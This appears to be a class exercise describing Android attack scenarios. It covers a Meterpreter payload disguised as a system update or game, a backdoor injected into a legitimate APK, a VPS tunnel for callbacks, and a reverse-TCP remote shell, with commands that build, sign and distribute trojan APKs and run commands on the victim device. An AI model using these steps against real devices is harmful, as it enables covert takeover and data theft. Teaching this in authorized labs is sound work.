# Class Exercise — Attack Scenarios

**Purpose:** Demonstrate how a malicious or repackaged APK can lead to full device compromise, and how an attacker can maintain access whenever the reverse_tcp connection is open.  
**Use only in authorized lab/class environments.**

---

## 1. Malicious standalone APK (“one download = full compromise”)

**Scenario:** Victim downloads and installs an APK that looks useful (e.g. “system update”, “free game”). The APK is actually a Meterpreter payload.

**Flow:**

1. Attacker generates a payload APK and signs it:  
   `./apk-tool.sh generate LHOST=VPS_IP LPORT=4444 --sign`
2. Attacker hosts the signed APK (e.g. on a website, link in message).
3. Victim installs and runs the app (e.g. taps “Open” or the app auto-starts).
4. Device connects back to the attacker’s listener (direct or via VPS tunnel).
5. Attacker gets a Meterpreter session and can run any command on the device via `run-on-target.py` (e.g. `id`, read files, exfiltrate data).

**Takeaway for class:** A single malicious APK install + run can give the attacker full access to the device whenever the app runs and the callback is reachable.

---

## 2. Injected APK (backdoor inside a “legitimate” app)

**Scenario:** Victim installs what they believe is a real app (e.g. a game or tool downloaded from a third-party site). The app is the original app **plus** an injected Meterpreter payload (repackaged/injected APK).

**Flow:**

1. Attacker obtains the original APK (e.g. game.apk).
2. Attacker injects the payload into it:  
   `./apk-tool.sh inject game.apk LHOST=VPS_IP LPORT=4444 --sign`
3. Attacker distributes the signed **injected** APK (e.g. `game-injected-signed.apk`) as “Game.apk”.
4. Victim installs and uses the app; the original app works, but the payload runs (e.g. on launch or in background).
5. Device connects back; attacker gets a session and full access via `run-on-target.py`.

**Takeaway for class:** Even “legitimate” apps can be repackaged to include a backdoor. Sideloading or downloading APKs from untrusted sources is dangerous.

---

## 3. Tunnel (VPS) — Callback from anywhere

**Scenario:** Attacker’s listener is behind NAT (e.g. home or lab). They run an FRP server (frps) on a VPS so the target can reach them.

**Flow:**

1. **VPS:** Run frps (see [tunnel/README.md](../tunnel/README.md)). Open ports 7000 (frpc) and 4444 (Meterpreter callback).
2. **Attacker machine:** Run frpc (tunnel VPS:4444 → localhost:4444) and the Metasploit listener on localhost:4444.
3. **Payload:** Generate or inject with **LHOST=VPS_IP** LPORT=4444 so the device connects to the VPS.
4. Target runs the APK → connects to VPS:4444 → frps forwards to attacker’s frpc → listener gets the session.
5. Attacker uses `run-on-target.py` for full access whenever the connection is open.

**Takeaway for class:** A single VPS can receive callbacks from anywhere; the attacker does not need a direct public IP.

---

## 4. Full access whenever reverse_tcp is open

**Scenario:** Once the payload has run and a Meterpreter session is active, the attacker can run arbitrary commands on the device for as long as the reverse_tcp connection stays open.

**Flow:**

1. Listener is running (direct or behind tunnel); payload has connected → session exists.
2. Attacker runs:  
   `msfrpcd -P yourpassword -S`  
   `MSFRPC_PASSWORD=yourpassword ./run-on-target.py`
3. Attacker gets an interactive shell on the device (`target>` prompt) and can run:
   - `id`, `cat /proc/version`, `pwd`
   - File access, data exfiltration, etc. (depending on payload and device).

**Takeaway for class:** One successful callback gives the attacker a remote shell; they can list and run commands and maintain access until the connection drops or the app is killed.

---

## Summary table

| Scenario              | What the victim sees        | Attacker action                          |
|-----------------------|----------------------------|------------------------------------------|
| Malicious APK         | Single app (fake/utility) | generate → sign → distribute → listen    |
| Injected APK          | “Normal” app (e.g. game)  | inject into real APK → sign → distribute |
| Tunnel (VPS)          | Same as above              | frps on VPS, frpc + listener at home     |
| Full access           | Nothing (background)       | run-on-target.py → shell on device        |

---

## Ethics and legal

- Use **only** in authorized penetration testing and lab/class environments.
- Unauthorized access to devices or networks is illegal. Obtain explicit permission before testing.
- Follow your institution’s and course’s acceptable-use and ethics policies.
